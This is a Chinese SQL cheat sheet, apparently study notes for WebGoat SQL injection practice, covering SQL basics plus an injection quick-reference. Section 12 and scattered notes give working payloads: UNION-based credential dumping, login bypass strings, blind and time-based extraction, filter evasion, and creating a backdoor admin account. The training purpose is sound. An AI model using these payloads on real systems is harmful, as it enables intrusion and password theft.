# SQL 基础总结

> 按分类整理，方便 WebGoat SQL 注入练习时查阅

---

## 目录

1. [DQL — 数据查询](#1-dql--数据查询)
2. [DML — 数据操作](#2-dml--数据操作)
3. [DCL — 数据控制](#3-dcl--数据控制)
4. [运算符与表达式](#4-运算符与表达式)
5. [字符串函数](#5-字符串函数)
6. [聚合函数](#6-聚合函数)
7. [UNION 联合查询](#7-union-联合查询)
8. [子查询](#8-子查询)
9. [DDL — 表结构操作](#9-ddl--表结构操作)
10. [系统元数据](#10-系统元数据)
11. [注释语法](#11-注释语法)
12. [注入视角速查](#12-注入视角速查)

---

## 1. DQL — 数据查询

> DQL = Data Query Language，只读不改，注入攻击最常用

### 1.1 基本结构

| 子句 | 作用 | 必须 | 顺序 |
|------|------|------|------|
| `SELECT` | 指定列 | ✅ | 1 |
| `FROM` | 指定表 | ✅ | 2 |
| `WHERE` | 过滤行 | ❌ | 3 |
| `GROUP BY` | 分组 | ❌ | 4 |
| `HAVING` | 过滤分组 | ❌ | 5 |
| `ORDER BY` | 排序 | ❌ | 6 |
| `LIMIT` | 限制行数 | ❌ | 7 |

```sql
SELECT   name, salary          -- 要哪些列（* = 全部）
FROM     employees             -- 从哪张表取
WHERE    department = 'Sales'  -- 只要哪些行
ORDER BY salary DESC           -- 按工资降序
LIMIT    10;                   -- 只要前 10 行
```

### 1.2 SELECT — 取列

```sql
-- 取全部列（性能差，注入时常用因为不知道列名）
SELECT * FROM users;

-- 取指定列
SELECT id, username, email FROM users;

-- 取列的别名（AS 可省略）
SELECT username AS name, email AS mail FROM users;
SELECT username name, email mail FROM users;         -- 简写

-- 取计算结果
SELECT id, salary * 1.1 FROM employees;              -- 工资涨 10%
SELECT id, CONCAT(first_name, ' ', last_name) FROM employees;  -- 拼成全名
```

### 1.3 WHERE — 过滤行

#### 比较运算符

| 运算符 | 含义 | 示例 |
|--------|------|------|
| `=` | 等于 | `WHERE id = 5` |
| `<>` 或 `!=` | 不等于 | `WHERE status <> 'closed'` |
| `>` | 大于 | `WHERE price > 100` |
| `<` | 小于 | `WHERE age < 18` |
| `>=` | 大于等于 | `WHERE score >= 60` |
| `<=` | 小于等于 | `WHERE stock <= 10` |
| `BETWEEN a AND b` | 闭区间 | `WHERE id BETWEEN 10 AND 20` |
| `IN (...)` | 枚举匹配 | `WHERE role IN ('admin','mod')` |
| `LIKE` | 模糊匹配 | `WHERE name LIKE 'J%'` |
| `IS NULL` | 是空值 | `WHERE email IS NULL` |
| `IS NOT NULL` | 非空 | `WHERE phone IS NOT NULL` |

```sql
-- BETWEEN 等价写法
WHERE id BETWEEN 10 AND 20
-- 等于
WHERE id >= 10 AND id <= 20

-- IN 等价写法
WHERE role IN ('admin', 'mod')
-- 等于
WHERE role = 'admin' OR role = 'mod'
```

#### LIKE 通配符

| 通配符 | 匹配 | 示例 | 能匹配什么 |
|--------|------|------|-----------|
| `%` | 0~任意个字符 | `'a%'` | a, ab, abc, admin |
| `_` | 恰好 1 个字符 | `'a_'` | ab, ac, a1（不匹配 a 或 abc） |

```sql
WHERE name LIKE 'J%'          -- J 开头
WHERE email LIKE '%@gmail%'   -- 包含 @gmail
WHERE phone LIKE '___-____'   -- 固定格式下划线数 = 位数
```

#### 逻辑连接词

| 连接词 | 含义 | 优先级 |
|--------|------|--------|
| `NOT` | 取反 | 最高 |
| `AND` | 同时满足 | 中 |
| `OR` | 任一满足 | 最低 |

```sql
-- 用括号明确顺序
SELECT * FROM users
WHERE (role = 'admin' OR role = 'mod')    -- 先算括号内
  AND status = 'active';                  -- 再算 AND

-- 不写括号的后果
WHERE role = 'admin' OR role = 'mod' AND status = 'active'
-- 等于
WHERE role = 'admin' OR (role = 'mod' AND status = 'active')
-- AND 优先级更高，先算后面那段
```

### 1.4 ORDER BY — 排序

```sql
SELECT * FROM products ORDER BY price;         -- 默认 ASC（升序）
SELECT * FROM products ORDER BY price DESC;    -- 降序
SELECT * FROM products ORDER BY category, price DESC;  -- 先按类别升序，同类内按价格降序
```

#### ORDER BY 列序号（注入专用）

| 写法 | 含义 |
|------|------|
| `ORDER BY 1` | 按第 1 列排序 |
| `ORDER BY 2` | 按第 2 列排序 |
| `ORDER BY n` | 按第 n 列排序，n 超出列数 → 报错 |

```sql
-- 注入探测：逐次增加数字，直到报错
' ORDER BY 1 --   → 正常，≥1 列
' ORDER BY 4 --   → 正常，≥4 列
' ORDER BY 5 --   → 报错 → 只有 4 列
```

### 1.5 LIMIT — 限制行数

```sql
SELECT * FROM users LIMIT 10;         -- 前 10 行
SELECT * FROM users LIMIT 5, 10;      -- 跳过前 5 行，取 10 行（第 6~15 行）
SELECT * FROM users LIMIT 10 OFFSET 5;  -- 同上，OFFSET 写法
```

---

## 2. DML — 数据操作

> DML = Data Manipulation Language，增删改

### 2.1 INSERT

```sql
-- 插入指定列
INSERT INTO users (name, email) VALUES ('Tom', 'tom@test.com');

-- 插入全部列（必须按表结构的列顺序提供值）
INSERT INTO users VALUES (100, 'Tom', 'tom@test.com', 'active');

-- 从查询结果插入（复制数据）
INSERT INTO users_archive SELECT * FROM users WHERE created_at < '2020-01-01';
```

### 2.2 UPDATE

```sql
-- 更新指定行
UPDATE users SET email = 'new@test.com' WHERE id = 1;

-- 更新多列
UPDATE users SET email = 'new@test.com', status = 'active' WHERE id = 1;

-- ⚠️ 不走 WHERE = 全表更新（通常不该这么做）
UPDATE users SET status = 'inactive';
```

### 2.3 DELETE

```sql
-- 删除指定行
DELETE FROM users WHERE id = 99;

-- ⚠️ 不走 WHERE = 全表清空
DELETE FROM users;
```

### 2.4 DML 通用警告

| 操作 | 无 WHERE 后果 |
|------|-------------|
| `UPDATE ...` | 全表每一行都被改 |
| `DELETE FROM ...` | 全表数据丢失 |

**永远在执行 UPDATE/DELETE 前先用 SELECT 测 WHERE 对不对。**

---

## 3. DCL — 数据控制

> DCL = Data Control Language，管理数据库用户权限，注入中通常用来**提权**（拿到更高权限后执行危险操作）

### 3.1 两种核心操作

| 命令 | 作用 | 方向 |
|------|------|------|
| `GRANT` | 授予权限 | 给出去 |
| `REVOKE` | 收回权限 | 拿回来 |

### 3.2 GRANT — 授予权限

```sql
-- 基本结构
GRANT 权限列表 ON 对象 TO 用户;

-- 示例：给用户 bob 授予 employees 表的查询权限
GRANT SELECT ON employees TO 'bob'@'localhost';

-- 授予多种权限（用逗号分隔）
GRANT SELECT, INSERT, UPDATE ON employees TO 'bob'@'localhost';

-- 授予某数据库所有表的权限
GRANT SELECT ON mydb.* TO 'bob'@'localhost';

-- 授予全部权限（管理员级别）
GRANT ALL PRIVILEGES ON *.* TO 'admin'@'localhost';
```

### 3.3 REVOKE — 收回权限

```sql
-- 结构和 GRANT 一样，换成 REVOKE
REVOKE 权限列表 ON 对象 FROM 用户;

-- 示例：收回 bob 对 employees 的删除权限
REVOKE DELETE ON employees FROM 'bob'@'localhost';

-- 收回全部权限
REVOKE ALL PRIVILEGES ON *.* FROM 'bob'@'localhost';
```

### 3.4 常用权限列表

| 权限 | 针对对象 | 允许做什么 |
|------|---------|-----------|
| `SELECT` | 表 | 查询数据 |
| `INSERT` | 表 | 插入行 |
| `UPDATE` | 表 | 修改行 |
| `DELETE` | 表 | 删除行 |
| `CREATE` | 数据库/表 | 新建库或表 |
| `ALTER` | 表 | 修改表结构（如加列） |
| `DROP` | 数据库/表 | 删除库或表 |
| `ALL PRIVILEGES` | 全部 | 所有权限 |

### 3.5 用户名的完整写法

```sql
'用户名'@'主机'        -- 固定格式：用户名 @ 允许从哪台机器连入

'bob'@'localhost'     -- 用户 bob，只能从本机连接
'bob'@'%'             -- 用户 bob，可以从任意机器连接（% = 通配符）
'bob'@'192.168.1.%'   -- 用户 bob，只能从 192.168.1.x 网段连接
```

### 3.6 DCL 在注入中的意义

```sql
-- 场景：你已经通过注入拿到了某个低权限用户账号，想知道自己有什么权限
SHOW GRANTS FOR CURRENT_USER();

-- 如果有 CREATE USER 权限，可以给自己建一个管理员账号
CREATE USER 'backdoor'@'%' IDENTIFIED BY 'password123';
GRANT ALL PRIVILEGES ON *.* TO 'backdoor'@'%';
```

---

## 4. 运算符与表达式

### 3.1 算术运算符

| 运算符 | 含义 | 示例 |
|--------|------|------|
| `+` | 加 | `salary + 1000` |
| `-` | 减 | `price - discount` |
| `*` | 乘 | `price * quantity` |
| `/` | 除 | `total / count` |
| `%` | 取余 | `id % 2 = 0`（偶数行） |

```sql
SELECT name, salary * 1.1 AS new_salary FROM employees;
SELECT * FROM products WHERE price * quantity > 10000;
```

### 3.2 比较运算的特殊点

```sql
-- NULL 不能直接用 = 判断
WHERE email = NULL      -- ❌ 永远不成立
WHERE email IS NULL     -- ✅ 正确判断 NULL
WHERE email IS NOT NULL -- ✅ 判断非空

-- NULL 参与的运算结果都是 NULL
SELECT 1 + NULL;  -- → NULL
SELECT CONCAT('hello', NULL);  -- → NULL
```

### 3.3 类型转换隐式规则

```sql
-- 字符串 vs 数字
WHERE id = '5'    -- MySQL 自动把 '5' 转成数字 5，可以匹配
WHERE name = 123  -- MySQL 把 123 转成 '123'，然后和 name 列比较

-- 整数行 vs 布尔
SELECT 1=1;       -- → 1（MySQL 中 1 代表 true）
SELECT 1=0;       -- → 0（MySQL 中 0 代表 false）

-- 所以注入时：' OR '1'='1 等价于 ' OR 1=1
```

---

## 5. 字符串函数

| 函数 | 作用 | 示例 | 结果 |
|------|------|------|------|
| `CONCAT(a,b,...)` | 拼接 | `CONCAT('a','b','c')` | `'abc'` |
| `CONCAT_WS(s,a,b)` | 用分隔符拼接 | `CONCAT_WS('-','2024','01','15')` | `'2024-01-15'` |
| `SUBSTRING(s,start,len)` | 截取子串 | `SUBSTRING('hello',2,3)` | `'ell'` |
| `LENGTH(s)` | 字节长度 | `LENGTH('中文')` | 视编码而定 |
| `CHAR_LENGTH(s)` | 字符数 | `CHAR_LENGTH('中文')` | `2` |
| `UPPER(s)` / `LOWER(s)` | 大小写 | `UPPER('abc')` | `'ABC'` |
| `TRIM(s)` | 去两端空格 | `TRIM(' a ')` | `'a'` |
| `REPLACE(s,old,new)` | 替换 | `REPLACE('aba','a','x')` | `'xbx'` |
| `LEFT(s,n)` / `RIGHT(s,n)` | 取左/右 n 字符 | `LEFT('hello',2)` | `'he'` |
| `REVERSE(s)` | 反转 | `REVERSE('abc')` | `'cba'` |

```sql
-- 注入实战：把多列合并成一列
SELECT CONCAT(username, ':', password) FROM users;
-- → admin:123456

-- 注入实战：逐字符猜解（盲注）
SELECT SUBSTRING(password, 1, 1) FROM users WHERE username = 'admin';
-- → 返回密码的第一个字符
```

---

## 6. 聚合函数

### 5.1 常用聚合函数

| 函数 | 作用 | 忽略 NULL |
|------|------|----------|
| `COUNT(*)` | 统计行数 | —（不忽略） |
| `COUNT(col)` | 统计非 NULL 值的数量 | ✅ |
| `SUM(col)` | 求和 | ✅ |
| `AVG(col)` | 平均值 | ✅ |
| `MAX(col)` | 最大值 | ✅ |
| `MIN(col)` | 最小值 | ✅ |
| `GROUP_CONCAT(col)` | 多行合并为一串 | ✅ |

### 5.2 GROUP_CONCAT（注入神器）

```sql
-- 普通查询：一条记录一行
SELECT password FROM users;
-- 结果:
--   123456
--   pass1
--   abc789
-- （占 3 行，可能被页面分页截断）

-- GROUP_CONCAT：所有行压到一个字符串里
SELECT GROUP_CONCAT(password) FROM users;
-- 结果: 123456,pass1,abc789  ← 一行搞定

-- 自定义分隔符
SELECT GROUP_CONCAT(username, ':', password SEPARATOR ' | ') FROM users;
-- 结果: admin:123456 | john:pass1 | tom:abc789
```

### 5.3 GROUP BY — 分组统计

```sql
-- 每个部门多少人
SELECT department, COUNT(*) FROM employees GROUP BY department;

-- 每个部门平均工资
SELECT department, AVG(salary) FROM employees GROUP BY department;

-- 人数超过 5 的部门（HAVING 过滤分组，WHERE 过滤行）
SELECT department, COUNT(*) AS cnt
FROM employees
GROUP BY department
HAVING cnt > 5;
```

| 区别 | `WHERE` | `HAVING` |
|------|---------|----------|
| 过滤对象 | 原始行 | 分组后的结果 |
| 执行时机 | GROUP BY 之前 | GROUP BY 之后 |
| 能否用聚合函数 | ❌ | ✅ |

---

## 7. UNION 联合查询

### 6.1 规则

| 规则 | 说明 |
|------|------|
| 列数相同 | 左边 SELECT 几列，右边也必须几列 |
| 类型兼容 | 对应列的数据类型要能隐式转换 |
| 列名取左 | 结果集的列名以左边为准 |
| `UNION` 去重 | 默认去掉重复行 |
| `UNION ALL` 保留全部 | 性能更好，不去重 |

### 6.2 基本用法

```sql
-- 产品搜索 + 公告
SELECT id, title FROM products WHERE title LIKE '%关键词%'
UNION
SELECT id, title FROM announcements WHERE title LIKE '%关键词%';
```

### 6.3 注入中的 UNION 打法

```sql
-- 假设原始查询是 3 列
-- 第1步：判断列数
' ORDER BY 3 --    → 正常
' ORDER BY 4 --    → 报错，只有 3 列

-- 第2步：找哪些列会显示在页面上
' UNION SELECT 1, 2, 3 --
-- 页面上出现 2 和 3 → 第 2、3 列回显

-- 第3步：用回显位读数据
' UNION SELECT 1, username, password FROM users --
```

### 6.4 列数不匹配的解决

```sql
-- 表有 5 列，但只想知道一部分 → 用 NULL 占位
' UNION SELECT NULL, username, password, NULL, NULL FROM users --
-- NULL 可以匹配任何类型，不会因为类型不兼容报错

-- 多列信息拼成一列（绕过列数限制）
' UNION SELECT 1, CONCAT(username, '---', password), 3 FROM users --
```

---

## 8. 子查询

### 7.1 标量子查询（返回单个值）

```sql
-- 查工资高于平均值的人
SELECT name, salary FROM employees
WHERE salary > (SELECT AVG(salary) FROM employees);
```

### 7.2 行子查询（返回一行多列）

```sql
-- 查和 Bob 同部门同工资的人
SELECT * FROM employees
WHERE (department, salary) = (
    SELECT department, salary FROM employees WHERE name = 'Bob'
);
```

### 7.3 表子查询（返回多行多列）

```sql
-- FROM 子句中用子查询
SELECT dept, MAX(salary) FROM (
    SELECT department AS dept, salary FROM employees WHERE status = 'active'
) AS active_emps
GROUP BY dept;

-- IN 子句中用子查询
SELECT * FROM employees
WHERE department IN (
    SELECT department FROM departments WHERE location = 'New York'
);
```

### 7.4 EXISTS — 判断子查询是否有结果

```sql
-- 有订单的用户
SELECT * FROM users
WHERE EXISTS (
    SELECT 1 FROM orders WHERE orders.user_id = users.id
);
```

---

## 9. DDL — 表结构操作

> DDL = Data Definition Language，通常注入用不到，但理解表结构有帮助

```sql
-- 建表
CREATE TABLE users (
    id INT PRIMARY KEY AUTO_INCREMENT,
    username VARCHAR(50) NOT NULL,
    email VARCHAR(100),
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

-- 改表（加列）
ALTER TABLE users ADD COLUMN phone VARCHAR(20);

-- 改表（改列类型）
ALTER TABLE users MODIFY COLUMN username VARCHAR(100);

-- 删表
DROP TABLE users;

-- 清空表（保留结构，数据全删，不可回滚）
TRUNCATE TABLE users;
```

---

## 10. 系统元数据

> 读取数据库"自身结构信息"的表，注入最后一步必用

### 9.1 MySQL / MariaDB

```sql
-- 列出所有数据库
SELECT schema_name FROM information_schema.schemata;

-- 列出当前库的所有表
SELECT table_name FROM information_schema.tables
WHERE table_schema = DATABASE();

-- 列出某表的所有列
SELECT column_name FROM information_schema.columns
WHERE table_name = 'users';

-- DATABASE() = 返回当前数据库名
```

### 9.2 SQLite

```sql
-- 列出所有表
SELECT name FROM sqlite_master WHERE type = 'table';

-- 查看建表语句（含列定义）
SELECT sql FROM sqlite_master WHERE type = 'table' AND name = 'users';
```

### 9.3 SQL Server

```sql
SELECT name FROM sysobjects WHERE xtype = 'U';  -- 所有用户表
SELECT name FROM syscolumns WHERE id = OBJECT_ID('users');  -- 某表的列
```

---

## 11. 注释语法

| 数据库 | 单行 | 多行 | 特有关键字 |
|--------|------|------|-----------|
| MySQL | `-- ` 或 `#` | `/* */` | `#` |
| PostgreSQL | `-- ` | `/* */` | — |
| SQLite | `-- ` | `/* */` | — |
| SQL Server | `-- ` | `/* */` | — |
| Oracle | `-- ` | `/* */` | — |

```sql
-- 这是注释（注意：-- 后面必须有空格）
#  这是 MySQL 特有的注释
/* 这是
   多行注释 */

-- 注入中的关键用法：注释掉后面的 SQL
SELECT * FROM users WHERE id = '1' OR '1'='1' -- ' AND status = 'active';
--                                           ↑↑ 从这开始全部失效
```

---

## 12. 注入视角速查

### 11.1 注入全流程 SQL 速查

| 步骤 | 用的 SQL | 目的 |
|------|---------|------|
| 找注入点 | `'` `"` `')` | 闭合前面的字符串，报错即发现 |
| 闭合逃出 | `' -- ` `' #` | 闭合引号 + 注释后面 |
| 探测列数 | `' ORDER BY n -- ` | n 逐次 +1，直到报错 |
| 找回显位 | `' UNION SELECT 1,2,3 -- ` | 看页面上显示哪几个数字 |
| 读库名 | `' UNION SELECT 1,database(),3 -- ` | 拿到当前数据库名 |
| 读表名 | `' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database() -- ` | 列出所有表 |
| 读列名 | `' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users' -- ` | 列出 users 表的所有列 |
| 偷数据 | `' UNION SELECT 1,CONCAT(username,':',password),3 FROM users -- ` | 一次性拿走所有账号密码 |

### 11.2 永真 / 永假条件

```sql
-- 永真：让 WHERE 对所有行都成立
' OR '1'='1
' OR 1=1 --
' OR 'a'='a

-- 永假：让查询不返回任何行（配合 UNION，清空原查询结果）
' AND 1=2 --
' AND 'a'='b
```

### 11.3 万能登录绕过

```sql
-- 用户名字段输入（前提是密码验证逻辑拼接了完整的 SQL）
admin' --
admin' #
' OR '1'='1' --
' UNION SELECT 1, 'admin', '任意密码' --
```

### 11.4 盲注逐字符猜解

```sql
-- 布尔盲注：逐个字符猜
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'), 1, 1) = 'a' --
-- 页面正常 → 第一个字符是 'a'
-- 页面异常 → 不是 'a'，换一个字符试

-- 时间盲注：用延时判断
' AND IF(SUBSTRING((SELECT password FROM users WHERE username='admin'), 1, 1) = 'a', SLEEP(5), 0) --
-- 页面延迟 5 秒 → 是 'a'
-- 页面立即返回 → 不是 'a'
```

### 11.5 常见过滤绕过

| 过滤 | 绕过方式 |
|------|---------|
| 空格被过滤 | 用 `/**/` 或 `%0a`（换行符）替代 |
| 关键字被过滤 | 双写：`SELSELECTECT`，中间截掉留下 `SELECT` |
| 引号被过滤 | 用十六进制：`0x61646d696e` 代替 `'admin'` |
| 等号被过滤 | 用 `LIKE`：`WHERE name LIKE 'admin'` |
| 逗号被过滤 | 用 `JOIN` 替代逗号分隔列名 |
